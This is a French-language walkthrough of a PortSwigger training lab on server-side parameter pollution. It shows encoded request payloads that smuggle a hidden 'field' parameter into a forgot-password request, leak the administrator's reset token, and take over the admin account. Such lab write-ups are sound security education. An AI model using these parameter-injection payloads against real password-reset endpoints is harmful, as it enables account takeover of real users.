---
icon: plug
---

# Pollution de paramètres côté serveur dans la query string

### Exploiting server-side parameter pollution in a query string

{% embed url="https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-query-string" %}

**Objectif du laboratoire**\
Se connecter en tant qu’administrateur puis supprimer l’utilisateur **carlos**.

#### Fonctionnalité _Forgot password_

Une fonctionnalité de réinitialisation de mot de passe est disponible.

<figure><img src="../../.gitbook/assets/{9B732EA6-DD9F-4789-BCAF-FCEC70EE0235}.png" alt=""><figcaption></figcaption></figure>

La requête envoyée côté serveur est la suivante :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator
```

La réponse du serveur est :

```json
{
    "type":"email",
    "result":"*****@normal-user.net"
}
```

<figure><img src="../../.gitbook/assets/{A54A7CCD-2894-4089-AE15-958835C18396}.png" alt=""><figcaption></figcaption></figure>

#### Tentatives de pollution de paramètres

On essaie d’ajouter un nouveau paramètre via `&` :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&test=test
```

ou encodé :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26test=test
```

Le serveur répond :

```json
{
    "error": "Parameter is not supported."
}
```

#### Utilisation du caractère `#`

Avec `#`, le comportement change :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator#test=test
```

ou encodé :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%23test=test
```

Réponse du serveur :

```json
{
    "error": "Field not specified."
}
```

Cela indique l’existence d’un paramètre **field** attendu côté serveur.

#### Découverte du paramètre `field`

On envoie alors :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&field=test
```

Ensuite, on combine `field` avec `#` pour injecter des valeurs supplémentaires :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&field=x#
```

ou encodé :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26field=x%23
```

<figure><img src="../../.gitbook/assets/{AFCCC233-C3E2-4A82-AD56-82807CA60D76}.png" alt=""><figcaption></figcaption></figure>

En testant différentes **server-side variable names**, on obtient une réponse valide avec le code **200**, révélant les champs **email** et **username**.

<figure><img src="../../.gitbook/assets/{36C55901-E1A3-4812-8033-3D1F36570C6A}.png" alt=""><figcaption></figcaption></figure>

#### Analyse du fichier JavaScript _forgot-password.js_

Un fichier JavaScript accessible révèle la logique suivante :

* Les données du formulaire sont encodées manuellement.
* La requête est envoyée via `fetch` en POST.
* Si la réponse contient la propriété `result`, le message _Please check your email_ est affiché.
* Un paramètre **reset-token** est récupéré depuis la query string :

```javascript
let forgotPwdReady = (callback) => {
    if (document.readyState !== "loading") callback();
    else document.addEventListener("DOMContentLoaded", callback);
}

function urlencodeFormData(fd){
    let s = '';
    function encode(s){ return encodeURIComponent(s).replace(/%20/g,'+'); }
    for(let pair of fd.entries()){
        if(typeof pair[1]=='string'){
            s += (s?'&':'') + encode(pair[0])+'='+encode(pair[1]);
        }
    }
    return s;
}

const validateInputsAndCreateMsg = () => {
    try {
        const forgotPasswordError = document.getElementById("forgot-password-error");
        forgotPasswordError.textContent = "";
        const forgotPasswordForm = document.getElementById("forgot-password-form");
        const usernameInput = document.getElementsByName("username").item(0);
        if (usernameInput && !usernameInput.checkValidity()) {
            usernameInput.reportValidity();
            return;
        }
        const formData = new FormData(forgotPasswordForm);
        const config = {
            method: "POST",
            headers: {
                "Content-Type": "x-www-form-urlencoded",
            },
            body: urlencodeFormData(formData)
        };
        fetch(window.location.pathname, config)
            .then(response => response.json())
            .then(jsonResponse => {
                if (!jsonResponse.hasOwnProperty("result"))
                {
                    forgotPasswordError.textContent = "Invalid username";
                }
                else
                {
                    forgotPasswordError.textContent = `Please check your email: "${jsonResponse.result}"`;
                    forgotPasswordForm.className = "";
                    forgotPasswordForm.style.display = "none";
                }
            })
            .catch(err => {
                forgotPasswordError.textContent = "Invalid username";
            });
    } catch (error) {
        console.error("Unexpected Error:", error);
    }
}

const displayMsg = (e) => {
    e.preventDefault();
    validateInputsAndCreateMsg(e);
};

forgotPwdReady(() => {
    const queryString = window.location.search;
    const urlParams = new URLSearchParams(queryString);
    const resetToken = urlParams.get('reset-token');
    if (resetToken)
    {
        window.location.href = `/forgot-password?reset_token=${resetToken}`;
    }
    else
    {
        const forgotPasswordBtn = document.getElementById("forgot-password-btn");
        forgotPasswordBtn.addEventListener("click", displayMsg);
    }
});
```

Cela confirme l’existence d’un paramètre **reset\_token** exploitable.

#### Exploitation du paramètre `reset_token`

On injecte alors ce paramètre via la pollution serveur :

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26field=reset_token%23
```

Le serveur répond :

```json
{
    "type":"reset_token","result":"62ptz5mdgs48omh0u3uf3z7b7w9kiybt"
}
```

<figure><img src="../../.gitbook/assets/{2143BA52-D807-4754-A6C9-5D412B0E791D}.png" alt=""><figcaption></figcaption></figure>

#### Réinitialisation du mot de passe administrateur

En utilisant le token obtenu, on accède à l’URL suivante :

```bash
/forgot-password?reset_token=62ptz5mdgs48omh0u3uf3z7b7w9kiybt
```

Cela permet de réinitialiser le mot de passe de l’administrateur, se connecter avec ce compte, puis supprimer l’utilisateur **carlos**, validant ainsi le laboratoire.

<figure><img src="../../.gitbook/assets/{A489DFA8-7409-4871-B5B3-58243240F22D}.png" alt=""><figcaption></figcaption></figure>
